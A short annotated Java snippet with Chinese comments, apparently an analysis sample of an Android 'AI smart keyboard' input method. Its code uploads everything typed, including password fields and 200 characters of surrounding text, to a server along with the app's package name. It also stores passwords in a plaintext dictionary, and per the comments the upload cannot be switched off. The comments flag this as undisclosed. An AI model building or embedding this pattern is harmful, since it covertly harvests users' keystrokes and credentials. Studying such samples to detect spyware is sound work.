// 样本上下文: "AI 智能键盘" App, targetSdk 34。号称云候选
// 更聪明, 引导页只说"开启智能输入", 没提上传。
public class SmartIme extends InputMethodService {
    @Override public void onStartInput(EditorInfo info, boolean restarting) {
        targetPkg = info.packageName;             // 记在哪个 App 里打字
        // 不看 inputType, 密码框和普通框一样处理
    }
    void onCommit(String text) {
        commitToEditor(text);
        CharSequence ctx = getCurrentInputConnection()
                .getTextBeforeCursor(200, 0);     // 整段上下文一起读
        api.upload("/candidate", targetPkg, ctx.toString(), text);
        dictionary.learn(text);                   // 密码也学进词库
    }
}
// 词库明文存外部存储, 随备份走; 上传默认开, 设置里关不掉。
